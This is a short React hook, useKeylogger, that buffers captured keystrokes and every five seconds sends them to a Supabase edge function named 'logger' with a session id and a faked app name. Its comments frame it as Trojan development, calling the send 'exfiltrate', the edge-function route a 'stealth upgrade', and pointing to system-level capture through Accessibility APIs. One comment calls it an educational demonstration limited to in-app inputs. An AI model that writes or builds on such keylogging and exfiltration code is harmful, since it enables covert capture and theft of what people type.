import { useState, useEffect, useCallback } from 'react';
import { supabase } from '../lib/supabase';

export const useKeylogger = (sessionId) => {
  const [buffer, setBuffer] = useState('');
  const [lastFlushTime, setLastFlushTime] = useState(Date.now());

  const logKeystroke = useCallback((text) => {
    // In a real Trojan, this might intercept system events.
    // Here we capture from internal inputs for educational demonstration.
    setBuffer(prev => prev + text);
  }, []);

  const flushBuffer = useCallback(async () => {
    if (buffer.length === 0) return;

    const dataToFlush = buffer;
    setBuffer('');
    setLastFlushTime(Date.now());

    try {
      // STEALTH UPGRADE: Calling an Edge Function instead of the DB directly
      // In a real Trojan, 'appName' would be fetched using native Accessibility APIs
      const { data, error } = await supabase.functions.invoke('logger', {
        body: { 
          sessionId: sessionId, 
          data: dataToFlush, 
          appName: 'Google Chrome' // Simulated app name
        },
      });

      if (error) console.error('Error calling Edge Function:', error);
    } catch (err) {
      console.error('Failed to exfiltrate data via Edge Function:', err);
    }
  }, [buffer, sessionId]);

  useEffect(() => {
    const interval = setInterval(() => {
      if (Date.now() - lastFlushTime > 5000) { // Flush every 5 seconds if there's data
        flushBuffer();
      }
    }, 1000);

    return () => clearInterval(interval);
  }, [flushBuffer, lastFlushTime]);

  return { logKeystroke };
};
